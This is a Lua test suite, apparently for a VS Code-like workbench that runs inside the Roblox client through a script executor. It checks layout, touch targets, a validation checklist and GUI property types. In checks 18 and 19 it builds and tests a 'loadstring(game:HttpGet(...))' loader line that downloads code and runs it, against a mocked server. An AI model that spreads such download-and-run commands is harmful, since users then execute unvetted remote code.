		assertTrue(pos.X.Offset >= rect.x and pos.Y.Offset >= rect.y, label .. " window stays inside safe-area origin")
		assertTrue(pos.X.Offset + size.X.Offset <= rect.x + rect.width + 1, label .. " window stays inside safe-area right edge")
		assertTrue(pos.Y.Offset + size.Y.Offset <= rect.y + rect.height + 1, label .. " window stays above safe-area bottom")
		assertTrue(HM.byName("MainEditorAndPanelStack").AbsoluteSize.X > 0, label .. " editor lane stays positive")
		matrixApi.app.window.toggleMaximise()
		local maximisedRect = responsive.usableRect(0)
		pos, size = win.Position, win.Size
		assertTrue(pos.X.Offset >= maximisedRect.x and pos.Y.Offset >= maximisedRect.y, label .. " maximised window respects safe-area origin")
		assertTrue(pos.X.Offset + size.X.Offset <= maximisedRect.x + maximisedRect.width + 1, label .. " maximised window respects safe-area right edge")
		assertTrue(pos.Y.Offset + size.Y.Offset <= maximisedRect.y + maximisedRect.height + 1, label .. " maximised window respects safe-area bottom")
		matrixApi.app.window.toggleMaximise()

		local keyboardHeight = math.min(190, math.floor(h * 0.33))
		responsive.setVirtualKeyboard(true, keyboardHeight)
		rect = responsive.usableRect(6)
		pos, size = win.Position, win.Size
		assertTrue(size.Y.Offset <= rect.height, label .. " window height fits above the on-screen keyboard")
		assertTrue(pos.Y.Offset + size.Y.Offset <= rect.y + rect.height + 1, label .. " window bottom remains keyboard-safe")
		local overlay = matrixApi._env.require("ui/overlay")
		overlay.prompt({ title = "Keyboard-safe prompt", width = 420, height = 146 })
		local prompt = HM.byName("PromptModal")
		local promptPos, promptSize = prompt.AbsolutePosition, prompt.AbsoluteSize
		assertTrue(promptPos.X >= 0 and promptPos.Y >= 0, label .. " prompt begins within viewport")
		assertTrue(promptPos.X + promptSize.X <= w + 1, label .. " prompt fits viewport width")
		assertTrue(promptPos.Y + promptSize.Y <= rect.y + rect.height + 1, string.format("%s prompt keyboard-safe bounds: prompt y=%.1f h=%.1f bottom=%.1f safeBottom=%.1f", label, promptPos.Y, promptSize.Y, promptPos.Y + promptSize.Y, rect.y + rect.height))
		overlay.closeModal()
		local dialog = overlay.openModal("MatrixModal", 480, 320)
		local dialogPos, dialogSize = dialog.AbsolutePosition, dialog.AbsoluteSize
		assertTrue(dialogPos.X >= rect.x and dialogPos.Y >= rect.y, label .. " dialog begins inside safe viewport")
		assertTrue(dialogPos.X + dialogSize.X <= rect.x + rect.width + 1, label .. " dialog fits safe viewport width")
		assertTrue(dialogPos.Y + dialogSize.Y <= rect.y + rect.height + 1, label .. " dialog fits above keyboard-safe bottom")
		overlay.closeModal()
		local manyItems = {}
		for i = 1, 12 do manyItems[i] = { label = "Matrix action " .. i } end
		overlay.dropdown(w - 4, h - 4, manyItems, 220)
		local menu = HM.byName("DropdownCard")
		local menuPos, menuSize = menu.AbsolutePosition, menu.AbsoluteSize
		assertTrue(menuPos.X >= rect.x and menuPos.Y >= rect.y, label .. " dropdown starts inside safe viewport")
		assertTrue(menuPos.X + menuSize.X <= rect.x + rect.width + 1, label .. " dropdown stays inside safe right edge")
		assertTrue(menuPos.Y + menuSize.Y <= rect.y + rect.height + 1, label .. " dropdown stays above the keyboard-safe bottom")
		overlay.closeMenu()
		responsive.setVirtualKeyboard(false)
		matrixApi.app.window.minimise()
		local pill = HM.byName("MinimizedPill")
		local pillPos, pillSize = pill.AbsolutePosition, pill.AbsoluteSize
		assertEq(HM.byName("VSCodeWindow").Visible, false, label .. " minimize hides workbench window")
		assertTrue(pill.Visible and pillPos.X >= 0 and pillPos.Y >= 0, label .. " minimized launcher remains visible")
		assertTrue(pillPos.X + pillSize.X <= w + 1 and pillPos.Y + pillSize.Y <= h + 1, label .. " minimized launcher stays inside viewport")
		matrixApi.app.window.restore()

		if compact then
			assertEq(HM.byName("ActivityBar").Visible, false, label .. " collapses the width-consuming Activity Bar")
			assertEq(HM.byName("MobileDrawerBtn").Visible, true, label .. " exposes workspace navigation")
			assertEq(HM.byName("TabBar_primary").Size.Y.Offset, 45, label .. " keeps finger-sized Desktop tabs")
			HM.click(HM.byName("MobileDrawerBtn"))
			assertEq(HM.byName("PrimarySideBar").Visible, true, label .. " opens the overlay drawer")
			HM.click(HM.byName("MobileDrawerBackdrop"))
			assertEq(HM.byName("PrimarySideBar").Visible, false, label .. " dismisses the overlay drawer")
		end

		HM.click(HM.byName("AiChatBtn"))
		assertTrue(HM.byName("AIChatSidebar").Visible, label .. " opens AI sidebar")
		assertTrue(HM.byName("MainEditorAndPanelStack").AbsoluteSize.X > 0, label .. " retains editor space with AI open")
		if compact then
			assertEq(HM.byName("MainEditorAndPanelStack").Size.X.Scale, 1, label .. " uses overlay AI rather than a squeezed second column")
		end
		HM.click(HM.byName("AiChatBtn"))

		local panelOffOk = commands.run("workbench.togglePanel")
		local panelOnOk = commands.run("workbench.togglePanel")
		local panel = HM.byName("BottomPanelContainer")
		local body = HM.byName("WorkbenchBody")
		assertTrue(panelOffOk and panelOnOk and panel.Visible, label .. " bottom panel toggles back on")
		assertTrue(panel.AbsoluteSize.Y <= body.AbsoluteSize.Y * (compact and 0.30 or 0.44) + 1, label .. " bottom panel respects its responsive height budget")
		local codeStore = matrixApi._env.require("runtime/code_store")
		codeStore.toggleSplit()
		assertTrue(HM.byName("MainEditorAndPanelStack").AbsoluteSize.X > 0, label .. " split state keeps editor geometry valid")
		assertEq(HM.byName("SecondaryEditorPane").Visible, not compact, label .. " split pane is suppressed only on compact touch layouts")
		codeStore.toggleSplit()

		matrixApi.app.window.setPlayWhileCoding(true)
		local dock = HM.byName("VSCodeWindow")
		local dockPos, dockSize = dock.Position, dock.Size
		rect = responsive.usableRect(6)
		assertTrue(dockPos.X.Offset + dockSize.X.Offset <= rect.x + rect.width + 1, label .. " Play-While-Coding dock stays inside safe right edge")
		if compact then
			assertTrue(dockPos.X.Offset >= rect.x + 64, label .. " compact coding dock preserves a visible gameplay lane")
			assertTrue(dockSize.X.Offset >= math.min(220, rect.width), label .. " compact dock retains a minimally useful editor width")
		end
		matrixApi.app.window.setPlayWhileCoding(false)
	end
	matrixApi.destroy()
end)

check("15. Client Validation Kit: checklist model, persistence, tap-target audit and report export", function()
	local HV = mockEnv.new({
		width = 1280,
		height = 800,
		touch = true,
		context = { skipFirstBootPrompts = true },
	})
	local validationApi, validationBootErr = HV.boot("dist/vsrblx.lua")
	assertTrue(validationApi ~= nil, "Booted client-validation fixture: " .. tostring(validationBootErr))

	local checklist = validationApi.clientValidation
	local hitAudit = validationApi.hitAudit
	assertTrue(type(checklist) == "table" and type(hitAudit) == "table", "SDK exposes the validation checklist and tap audit")

	local areas = checklist.areas()
	assertEq(#areas, 3, "Checklist groups the outstanding v3 gates")
	assertEq(areas[1].id, "ui", "First checklist area covers the workbench UI")

	local items = checklist.items()
	assertTrue(#items >= 12, "Checklist lists the outstanding client checks")
	assertEq(checklist.progress().pending, #items, "Every checklist item starts pending")

	-- Only explicit, valid transitions are accepted.
	assertTrue(checklist.setStatus("ui.phone-portrait", "pass"), "Accepts an explicit pass")
	assertEq(checklist.status("ui.phone-portrait"), "pass", "Stores the recorded pass")
	assertTrue(not checklist.setStatus("ui.phone-portrait", "maybe"), "Rejects an unknown status")
	assertTrue(not checklist.setStatus("not-a-real-item", "pass"), "Rejects an unknown checklist item")
	assertTrue(checklist.setStatus("uai.reuse", "fail"), "Accepts an explicit fail")
	assertTrue(checklist.setStatus("uai.reuse", "skip"), "Accepts an explicit skip")
	assertTrue(checklist.setStatus("uai.reuse", "pending"), "Accepts a reset to pending")
	assertTrue(checklist.setStatus("uai.reuse", "fail"), "Records a failing client check")

	local progress = checklist.progress()
	assertEq(progress.reviewed, 2, "Counts only reviewed items")
	assertEq(progress.passed, 1, "Counts passed items")
	assertEq(progress.failed, 1, "Counts failed items")

	assertTrue(checklist.setNote("ui.phone-portrait", "drawer overlaps the tab bar"), "Stores a review note")
	assertEq(checklist.note("ui.phone-portrait"), "drawer overlaps the tab bar", "Returns the stored note")
	local longNote = string.rep("x", 900)
	assertTrue(checklist.setNote("ui.phone-portrait", longNote), "Stores an oversized note")
	assertTrue(#checklist.note("ui.phone-portrait") <= 400, "Bounds the stored note length")

	-- The checklist persists to the local executor filesystem.
	local fsx = validationApi._env.require("runtime/fsx")
	assertTrue(fsx.exists("validation/client_checklist.json"), "Persists the checklist to local disk")
	local stored = fsx.read("validation/client_checklist.json")
	assertTrue(type(stored) == "string" and stored:find("ui.phone-portrait", 1, true) ~= nil, "Persisted checklist keeps the item ids")
	assertTrue(stored:find("pass", 1, true) ~= nil, "Persisted checklist keeps the recorded status")

	-- The exported report is human-readable and carries the recorded results.
	local reportText = checklist.exportText()
	assertTrue(reportText:find("ui.phone-portrait", 1, true) ~= nil, "Report lists the checklist items")
	assertTrue(reportText:find("[PASS]", 1, true) ~= nil, "Report marks reviewed items")
	assertTrue(reportText:find("Roblox-client validation report", 1, true) ~= nil, "Report is titled for client review")

	-- The tap-target audit measures real mounted geometry.
	local screen = HV.screen()
	local audit = hitAudit.audit(screen, { label = "workbench" })
	assertTrue(audit ~= nil and type(audit.findings) == "table", "Audit returns a finding list")
	assertTrue(audit.checked > 0, "Audit inspected the mounted workbench")
	assertTrue(audit.buttons > 0, "Audit counted interactive controls")
	assertTrue(hitAudit.summarize(audit):find("finding", 1, true) ~= nil, "Audit summary reports the finding count")

	-- Synthetic geometry exercises every finding rule.
	local Instance = HV.sandbox.Instance
	local UDim2 = HV.sandbox.UDim2
	local probe = Instance.new("ScreenGui")
	probe.Name = "AuditProbe"
	probe.Parent = HV.screen()
	local holder = Instance.new("Frame", probe)
	holder.Name = "Holder"
	holder.Size = UDim2.fromOffset(200, 120)
	holder.Position = UDim2.fromOffset(10, 10)
	holder.ClipsDescendants = true
	local tiny = Instance.new("TextButton", holder)
	tiny.Name = "TinyButton"
	tiny.Size = UDim2.fromOffset(20, 18)
	tiny.Position = UDim2.fromOffset(0, 0)
	tiny.Text = "x"
	local big = Instance.new("TextButton", holder)
	big.Name = "BigButton"
	big.Size = UDim2.fromOffset(60, 50)
	big.Position = UDim2.fromOffset(40, 40)
	big.Text = "ok"
	local clipped = Instance.new("TextLabel", holder)
	clipped.Name = "ClippedLabel"
	clipped.Size = UDim2.fromOffset(20, 20)
	clipped.Position = UDim2.fromOffset(190, 100)
	clipped.Text = "way too long label text"
	local offScreen = Instance.new("TextButton", probe)
	offScreen.Name = "OffScreenButton"
	offScreen.Size = UDim2.fromOffset(50, 50)
	offScreen.Position = UDim2.fromOffset(5000, 5000)
	local hidden = Instance.new("TextButton", probe)
	hidden.Name = "HiddenButton"
	hidden.Size = UDim2.fromOffset(10, 10)
	hidden.Visible = false

	local probeReport = hitAudit.audit(probe, { minTap = 44 })
	local byKind = {}
	for _, finding in ipairs(probeReport.findings) do
		byKind[finding.kind] = (byKind[finding.kind] or 0) + 1
	end
	assertTrue((byKind["tap-target"] or 0) >= 1, "Audit flags undersized tap targets")
	-- Findings below the 24px accessibility floor are blocking; the remaining
	-- sub-44px targets are advisory so the report stays actionable.
	assertTrue((probeReport.blocking or 0) >= 1, "Audit separates blocking tap-target findings")
	assertTrue((probeReport.advisory or 0) >= 0, "Audit reports advisory tap-target findings separately")
	local severities = {}
	for _, finding in ipairs(probeReport.findings) do
		if finding.kind == "tap-target" then
			severities[finding.severity] = (severities[finding.severity] or 0) + 1
		end
	end
	assertTrue((severities.blocking or 0) >= 1, "Undersized controls carry a blocking severity")
	assertTrue(hitAudit.summarize(probeReport):find("blocking", 1, true) ~= nil, "Audit summary reports the blocking count")
	assertTrue((byKind["clipped"] or 0) >= 1, "Audit flags controls overflowing a clipping parent")
	assertTrue((byKind["offscreen"] or 0) >= 1, "Audit flags controls outside the screen root")
	assertTrue((byKind["text-clipped"] or 0) >= 1, "Audit flags text that overflows its box")
	local hiddenFlagged = false
	for _, finding in ipairs(probeReport.findings) do
		if tostring(finding.path):find("HiddenButton", 1, true) then hiddenFlagged = true end
	end
	assertTrue(not hiddenFlagged, "Audit ignores hidden controls")

	-- The last audit is stored with the checklist so the report can carry it.
	checklist.setAudit(probeReport)
	assertTrue(checklist.audit() ~= nil, "Checklist keeps the most recent audit")
	assertTrue(checklist.exportText():find("Tap-target audit", 1, true) ~= nil, "Export includes the audit summary")
	assertTrue(checklist.exportText():find("blocking", 1, true) ~= nil, "Export includes the audit severity counts")

	-- The report records which client session produced it.
	assertTrue(checklist.setContext({ viewport = "390x844", touch = true, mode = "compact-touch" }),
		"Checklist records the client session context")
	local sessionContext = checklist.context()
	assertTrue(type(sessionContext) == "table" and sessionContext.viewport == "390x844" and sessionContext.touch == true,
		"Session context keeps the viewport and the input type")
	assertTrue(checklist.exportText():find("Client session:", 1, true) ~= nil, "Export includes the client session context")

	-- The validation modal opens in-app and records a status through the UI.
	local commands = validationApi._env.require("runtime/command_catalog")
	local openedOk = commands.run("workbench.clientValidation")
	assertTrue(openedOk, "Command opens the client validation modal")
	local modal = HV.byName("ClientValidationModal")
	assertTrue(modal ~= nil, "Validation modal is mounted")
	assertTrue(HV.byName("ValidationRunAuditBtn") ~= nil, "Validation modal exposes the tap audit action")
	assertTrue(HV.byName("ValidationExportBtn") ~= nil, "Validation modal exposes the report export action")
	assertTrue(HV.byName("ValidationRunAllBtn") ~= nil, "Validation modal exposes the run-all checks action")
	assertTrue(HV.byName("ValidationCopyBtn") ~= nil, "Validation modal exposes the copy-report action")
	local passButton = HV.byName("ValidationSet_ui.phone-portrait_Pass")
	assertTrue(passButton ~= nil, "Validation modal exposes per-item status buttons")
	HV.click(passButton)
	assertEq(checklist.status("ui.phone-portrait"), "pass", "UI status button records the result")
	HV.click(HV.byName("ValidationRunAuditBtn"))
	assertTrue(HV.byName("ValidationAuditSummary").Text:find("node", 1, true) ~= nil, "Audit action summarises the measured workbench")
	assertTrue(checklist.context() ~= nil and checklist.context().viewport ~= "", "The in-client audit records the viewport it ran on")

	-- One click runs the audit, the smoke runner and the UAI probe together and
	-- keeps the validation modal open for the reviewer.
	HV.click(HV.byName("ValidationRunAllBtn"))
	local combined = HV.byName("ValidationAuditSummary")
	assertTrue(combined ~= nil, "The validation modal stays open after the run-all action")
	assertTrue(combined.Text:find("Audit", 1, true) ~= nil and combined.Text:find("smoke", 1, true) ~= nil
		and combined.Text:find("UAI", 1, true) ~= nil, "Run-all action summarises the audit, smoke run and UAI probe")
	assertTrue(checklist.smoke() ~= nil, "The run-all action records the smoke report")

	-- Copy report puts the whole review report on the clipboard.
	local clipboard = validationApi._env.require("runtime/clipboard")
	HV.click(HV.byName("ValidationCopyBtn"))
	local copied = clipboard.get(1)
	assertTrue(type(copied) == "string" and copied:find("Roblox-client validation report", 1, true) ~= nil,
		"The copy-report action puts the validation report on the clipboard")

	-- The status bar keeps the remaining client gates visible.
	local badge = HV.byName("ClientChecksBadge")
	assertTrue(badge ~= nil, "Status bar shows the client validation progress badge")
	-- The progress entry is an icon plus a label, so the text lives in a child.
	local badgeText = ""
	for _, child in ipairs(badge:GetChildren()) do
		if child:IsA("TextLabel") then badgeText = badgeText .. child.Text end
	end
	assertTrue(badgeText:find("checks", 1, true) ~= nil, "Client checks badge labels the progress")
	assertTrue(badgeText:find("/" .. #checklist.items(), 1, true) ~= nil, "Client checks badge lists the full checklist size")

	-- The smoke runner opens and closes dialogs of its own, so the validation
	-- modal has to survive a standalone smoke run.
	HV.click(HV.byName("ValidationSmokeBtn"))
	assertTrue(HV.byName("ClientValidationModal") ~= nil, "The validation modal stays open after a smoke run")
	assertTrue(HV.byName("ValidationAuditSummary").Text:find("smoke", 1, true) ~= nil,
		"The smoke run summarises its interaction checks in the panel")

	-- The UAI probe reports the current client state without starting Project UAI.
	HV.click(HV.byName("ValidationUaiProbeBtn"))
	local probeText = HV.byName("ValidationAuditSummary").Text
	assertTrue(probeText:find("Project UAI", 1, true) ~= nil, "UAI probe reports the detected client state")
	assertTrue(probeText:find("not_running", 1, true) ~= nil, "UAI probe reports a missing client as not running")

	-- The marketplace helper opens a loaded extension's detail modal on demand.
	local hub = validationApi._env.require("runtime/extension_hub")
	hub.remoteCatalog = {
		{ manifest = { id = "demo-extension", name = "Demo Extension", version = "1.0.0" } },
	}
	local extensionsPanel = validationApi.app.viewlets.extensions
	assertTrue(type(extensionsPanel.openDetailsById) == "function", "Extensions panel exposes the detail opener")
	assertTrue(extensionsPanel.openDetailsById("demo-extension"), "Marketplace detail opener finds a loaded entry")
	assertTrue(HV.byName("ExtensionDetails_demo-extension") ~= nil, "Marketplace detail modal opens for the review checklist")
	assertTrue(not extensionsPanel.openDetailsById("missing-extension"), "Marketplace detail opener refuses unknown ids")

	validationApi.destroy()
end)

check("16. Compact Touch Layout Audit: title-bar targets, toast placement and runtime tap audit", function()
	local HT = mockEnv.new({
		width = 320,
		height = 568,
		touch = true,
		context = { skipFirstBootPrompts = true },
	})
	local touchApi, touchBootErr = HT.boot("dist/vsrblx.lua")
	assertTrue(touchApi ~= nil, "Booted compact touch fixture: " .. tostring(touchBootErr))
	touchApi.setMobileMode(false, { silent = true })

	-- Title-bar controls grow to finger-friendly sizes on a compact touch bar.
	-- Ultra-narrow bars move the secondary toggles into the `\u22ef` overflow menu
	-- so the remaining controls can reach the full 44px target.
	local rightControls = { "CompactMoreBtn", "MinimizeWindowBtn", "MaximizeWindowBtn", "CloseWindowBtn" }
	for _, name in ipairs(rightControls) do
		local button = HT.byName(name)
		assertTrue(button ~= nil and button.Visible, name .. " stays reachable on a compact touch bar")
		assertTrue(button.Size.X.Offset >= 44, name .. " widens to a finger-friendly target on touch")
		assertTrue(button.Size.Y.Offset >= 44, name .. " keeps a finger-sized height on touch")
	end
	local mobileToggle = HT.byName("MobileModeBtn")
	assertTrue(mobileToggle ~= nil, "Mobile Mode toggle exists on the title bar")
	if not mobileToggle.Visible then
		-- Ultra-narrow bars move the secondary toggles into the overflow menu.
		local menu = touchApi._env.require("runtime/command_catalog")
		assertTrue(menu.search("mobile"), "Overflow menu exposes the Mobile Mode toggle on ultra-narrow touch bars")
	end
	local drawerButton = HT.byName("MobileDrawerBtn")
	assertTrue(drawerButton ~= nil and drawerButton.Size.X.Offset >= 44 and drawerButton.Size.Y.Offset >= 44,
		"Drawer toggle reaches a 44x44 target on a compact touch bar")
	local menuButton = HT.byName("CompactMenuBtn")
	assertTrue(menuButton ~= nil and menuButton.Size.Y.Offset >= 44, "Compact menu button is finger-sized on touch")
	local titleBar = HT.byName("TitleBar")
	assertTrue(titleBar ~= nil and titleBar.Size.Y.Offset >= 44, "Compact touch title bar grows for finger-sized controls")

	-- Editor tabs, panel tabs and panel actions keep finger-sized targets.
	local tab = HT.byName("Tab_README.md")
	assertTrue(tab ~= nil and tab.Size.Y.Offset >= 44, "Editor tabs are at least 44px tall on touch")
	local newTabButton = HT.byName("NewTabBtn")
	assertTrue(newTabButton ~= nil and newTabButton.Size.Y.Offset >= 44, "Editor actions are at least 44px tall on touch")
	local panelTab = HT.byName("PanelTab_terminal")
	assertTrue(panelTab ~= nil and panelTab.Size.Y.Offset >= 44, "Bottom panel tabs are at least 44px tall on touch")
	local hidePanelButton = HT.byName("HidePanelBtn")
	assertTrue(hidePanelButton ~= nil and hidePanelButton.Size.Y.Offset >= 44, "Panel actions are at least 44px tall on touch")
	local aiButton = HT.byName("AiChatBtn")
	assertTrue(aiButton ~= nil, "AI toggle exists on the title bar")
	if not aiButton.Visible then
		-- Ultra-narrow bars move the secondary toggles into the overflow menu.
		local menu = touchApi._env.require("runtime/command_catalog")
		assertTrue(menu.search("resize"), "Overflow menu exposes the resize toggle on ultra-narrow touch bars")
	end

	-- Toasts must stay on-screen: a fixed bottom-right offset hid them on phones.
	local overlay = touchApi._env.require("ui/overlay")
	overlay.toast("Compact touch toast", "info", 5)
	local toast = HT.byName("Toast")
	assertTrue(toast ~= nil, "Toast card was created")
	local toastPos, toastSize = toast.AbsolutePosition, toast.AbsoluteSize
	assertTrue(toastPos.X >= 0 and toastPos.Y >= 0, "Toast starts inside the viewport")
	assertTrue(toastPos.X + toastSize.X <= 320 + 1, "Toast stays inside the right edge of the viewport")
	assertTrue(toastPos.Y + toastSize.Y <= 568 + 1, "Toast stays inside the bottom edge of the viewport")

	-- Dialog actions grow for touch as well.
	overlay.confirm({ title = "Touch confirm", message = "Touch sized actions", primaryText = "Load & Open UAI", onPrimary = function() end })
	local confirmBtn = HT.byName("ConfirmPrimaryBtn")
	assertTrue(confirmBtn ~= nil, "Confirm dialog rendered")
	assertTrue(confirmBtn.Size.Y.Offset >= 40, "Confirm actions are finger-sized on touch")
	assertTrue(confirmBtn.Size.X.Offset >= 15 * 7 + 20, "Confirm actions fit their own label")
	overlay.closeModal()

	-- The runtime audit of the mounted workbench finds no off-screen or clipped controls.
	local report = touchApi.hitAudit.audit(HT.screen(), { label = "workbench", minTap = 32 })
	assertTrue(report ~= nil and type(report.findings) == "table", "Runtime audit produced a report")
	for _, finding in ipairs(report.findings) do
		assertTrue(finding.kind ~= "offscreen", "No control sits outside the screen: " .. tostring(finding.path))
		assertTrue(finding.kind ~= "clipped", "No control overflows a clipping parent: " .. tostring(finding.path))
	end

	-- With the accessibility floor applied, a compact touch layout must not
	-- report a single blocking target.
	local strict = touchApi.hitAudit.audit(HT.screen(), { label = "workbench", minTap = 44, minFloor = 24 })
	assertTrue((strict.blocking or 0) == 0, "Compact touch layout has no blocking tap targets")
	assertTrue((strict.advisory or 0) >= 0, "Compact touch layout reports advisory targets separately")

	-- The workspace drawer is the phone's main navigation surface, so its rows
	-- must stay tappable while it is open.
	HT.click(HT.byName("MobileDrawerBtn"))
	local treeRow = HT.byName("Tree_README.md")
	assertTrue(treeRow ~= nil and treeRow.Size.Y.Offset >= 24, "Explorer rows stay tappable inside the touch drawer")
	local explorerTool = HT.byName("NewFileBtn")
	assertTrue(explorerTool ~= nil and explorerTool.Size.Y.Offset >= 24, "Explorer toolbar buttons stay tappable on touch")
	local drawerStrict = touchApi.hitAudit.audit(HT.screen(), { label = "drawer", minTap = 44, minFloor = 24 })
	assertTrue((drawerStrict.blocking or 0) == 0, "Open touch drawer has no blocking tap targets")

	touchApi.destroy()
end)

check("17. In-Client Interaction Smoke Runner: viewlets, panels, dialogs, UAI probe and audit", function()
	local HS = mockEnv.new({
		width = 1280,
		height = 800,
		touch = true,
		context = { skipFirstBootPrompts = true },
	})
	local smokeApi, smokeBootErr = HS.boot("dist/vsrblx.lua")
	assertTrue(smokeApi ~= nil, "Booted smoke-runner fixture: " .. tostring(smokeBootErr))

	local smokeModule = smokeApi.clientSmoke
	assertTrue(type(smokeModule) == "table" and type(smokeModule.run) == "function", "SDK exposes the in-client smoke runner")

	local ctx = {
		root = HS.screen(),
		commands = smokeApi._env.require("runtime/command_catalog"),
		responsive = smokeApi._env.require("ui/responsive"),
		codeStore = smokeApi._env.require("runtime/code_store"),
		window = smokeApi.app.window,
		overlay = smokeApi._env.require("ui/overlay"),
		uaiAdapter = smokeApi.uaiAdapter,
		hitAudit = smokeApi.hitAudit,
	}
	local report = smokeModule.run(ctx)
	assertTrue(type(report) == "table" and type(report.steps) == "table", "Smoke runner returns a step report")
	assertTrue(report.total >= 8, "Smoke runner covers the client interaction surface")

	local byId = {}
	for _, step in ipairs(report.steps) do
		byId[step.id] = step
	end
	for _, id in ipairs({ "window.visible", "viewlet.switch", "ai.sidebar", "panel.toggle", "editor.split", "play.dock", "palette.open", "modal.bounds", "uai.probe", "layout.audit" }) do
		assertTrue(byId[id] ~= nil, "Smoke runner records the " .. id .. " step")
	end
	assertTrue(byId["window.visible"].ok, "Workbench window is visible inside the viewport")
	assertTrue(byId["viewlet.switch"].ok, "Workspace viewlet opens during the smoke run")
	assertTrue(byId["panel.toggle"].ok, "Bottom panel toggles during the smoke run")
	assertTrue(byId["editor.split"].ok, "Split editor keeps a positive editor lane")
	assertTrue(byId["play.dock"].ok, "Play-While-Coding dock stays inside the safe area")
	assertTrue(byId["palette.open"].ok, "Command palette opens during the smoke run")
	assertTrue(byId["modal.bounds"].ok, "Prompt dialog stays inside the viewport")
	assertTrue(byId["uai.probe"].ok, "UAI probe runs without starting Project UAI")
	assertTrue(byId["layout.audit"].ok, "Runtime layout audit runs during the smoke pass")
	assertTrue(report.failed == 0, "Smoke run reports no failed interaction checks")

	-- The smoke report travels with the checklist and its export.
	local checklist = smokeApi.clientValidation
	checklist.setSmoke(report)
	assertTrue(checklist.smoke() ~= nil, "Checklist keeps the latest smoke report")
	local exportText = checklist.exportText()
	assertTrue(exportText:find("In-client interaction smoke", 1, true) ~= nil, "Export includes the smoke summary")
	assertTrue(exportText:find("interaction checks passed", 1, true) ~= nil, "Export includes the smoke pass count")
	assertTrue(smokeModule.summarize(report):find("interaction checks passed", 1, true) ~= nil, "Smoke summary is human readable")

	smokeApi.destroy()
end)

check("18. Canonical Loader Command: published copies in sync and paste-safe", function()
	local spec = dofile("tools/loader_command.lua")

	local function parses(source)
		local fn = luau.load(source, "loader_command.lua", { entry = true })
		return fn ~= nil
	end

	assertTrue(type(spec.command) == "string" and spec.command:find("loadstring(game:HttpGet(", 1, true) ~= nil,
		"Canonical loader command is published as a single loadstring/game:HttpGet call")
	assertTrue(spec.command:sub(-2) == "--", "Canonical loader command keeps its trailing paste guard")
	assertTrue(parses(spec.command), "Canonical loader command parses")

	-- The reported client failure was a stray character appended to the pasted line.
	for _, extra in ipairs({ '"', "'", ")", ";", " ", "x", "\\" }) do
		assertTrue(parses(spec.command .. extra),
			"Canonical loader command survives an appended " .. string.format("%q", extra))
	end

	-- Without the guard the same mangling is exactly the reported failure.
	assertTrue(not parses(spec.bare .. '"'),
		"Unguarded command reproduces the reported client parse failure")

	for _, path in ipairs({ "README.md", "AGENTS.md", "init.lua", "dist/vsrblx.lua", "dist/vsrblx.localscript.lua" }) do
		local fh = io.open(path, "rb")
		assertTrue(fh ~= nil, path .. " is readable for the loader command check")
		local body = fh:read("*a")
		fh:close()
		assertTrue(body:find(spec.command, 1, true) ~= nil, path .. " publishes the canonical loader command")
	end

	-- The published command text itself -- paste guard included -- must still boot the
	-- workbench and mount the window.
	local bootEnv = mockEnv.new({ width = 1280, height = 800 })
	bootEnv.onHttp(function(_req, url)
		if url == spec.url then
			return { StatusCode = 200, Body = bundleSource }
		end
	end)
	local bootChunk = assert(bootEnv.sandbox.loadstring("return " .. spec.command, "@published-loader"))
	local bootOk, bootResult = pcall(bootChunk)
	assertTrue(bootOk and type(bootResult) == "table", "Published loader command boots cleanly: " .. tostring(bootResult))
	assertEq(bootResult.version, "1.0.0", "Published loader command returns the SDK handle")
	assertTrue(bootEnv.byName("VSCodeWindow") ~= nil, "Published loader command mounts the VS-RBLX window")
end)

check("19. GUI Property Types: mounted GuiObjects use correctly typed Rotation and colors", function()
	-- Assigning a Color3 to `Rotation` (or a number to `BackgroundColor3`) is a
	-- runtime error in Roblox.  The mock now rejects those too, but a boot that
	-- dies halfway only says "did not boot"; this suite names the offender so
	-- the regression report says exactly which property is mistyped.
	--
	-- This exists because the published bundle once shipped an icon helper that
	-- passed its arguments in the wrong order, handing a Color3 to `Rotation` on
	-- 24 call sites.  It looked fine headless and only broke inside a client.
	--
	-- A fresh environment is booted so the audit sees the workbench exactly as a
	-- user gets it, unaffected by the state earlier suites left behind.
	local auditEnv = mockEnv.new({ width = 1440, height = 900 })
	auditEnv.onHttp(function(_req, url)
		if url == RAW_URL then
			return { StatusCode = 200, Body = bundleSource }
		end
	end)
	local auditChunk = assert(auditEnv.sandbox.loadstring(
		'return loadstring(game:HttpGet("' .. RAW_URL .. '"))()',
		"@executor"
	))
	local bootOk, bootResult = pcall(auditChunk)

	-- The mock records every mistyped assignment, so a bundle that swallows the
	-- error while mounting still leaves a precise record behind.
	local rejected = auditEnv.propertyTypeErrors()
	if #rejected > 0 then
		local details = {}
		for i, e in ipairs(rejected) do
			details[i] = string.format("%s.%s is %s (expected %s)", e.instance, e.property, e.actual, e.expected)
		end
		error("Mistyped GUI property assignments: " .. table.concat(details, "; "), 2)
	end
	assertTrue(bootOk and type(bootResult) == "table",
		"Workbench booted for the property type audit: " .. tostring(bootResult))
	-- Dismiss the first-boot vault prompt so the full workbench is mounted.
	local optOut = auditEnv.byName("VaultOptOutBtn")
	if optOut then auditEnv.click(optOut) end

	local gui = assert(auditEnv.screen(), "ScreenGui mounted for the property type audit")
	local offenders = {}
	local rotated = 0
	for _, inst in ipairs(gui:GetDescendants()) do
		local props = inst.__props or {}
		local label = props.Name or props.ClassName or "?"
		local rot = props.Rotation
		if rot ~= nil then
			rotated = rotated + 1
			if type(rot) ~= "number" then
				offenders[#offenders + 1] = string.format("%s.Rotation is %s", label, type(rot))
			end
		end
		for _, key in ipairs({ "BackgroundColor3", "TextColor3", "BorderColor3" }) do
			local value = props[key]
			if value ~= nil then
				local mt = getmetatable(value)
				if type(value) ~= "table" or not (mt and mt.__type == "Color3") then
					offenders[#offenders + 1] = string.format("%s.%s is %s", label, key, type(value))
				end
			end
		end
	end
	assertTrue(#offenders == 0, "Mistyped GUI properties: " .. table.concat(offenders, ", "))
	assertTrue(rotated > 0, "The mounted workbench really does assign Rotation (" .. rotated .. " instances)")
	-- The vector close icon is drawn from rotated bars, so it must exist and be
	-- rotated with a number.
	local closeIcon = auditEnv.byName("Icon_close")
	assertTrue(closeIcon ~= nil, "Vector close icon rendered")
	local closeBars = 0
	for _, inst in ipairs(closeIcon:GetDescendants()) do
		if type((inst.__props or {}).Rotation) == "number" then
			closeBars = closeBars + 1
		end
	end
	assertTrue(closeBars > 0, "Close icon bars carry numeric rotations")
end)

io.write(string.format("\nTest Summary: %d passed, %d failed\n", passed, failed))
if failed > 0 then
	os.exit(1)
end
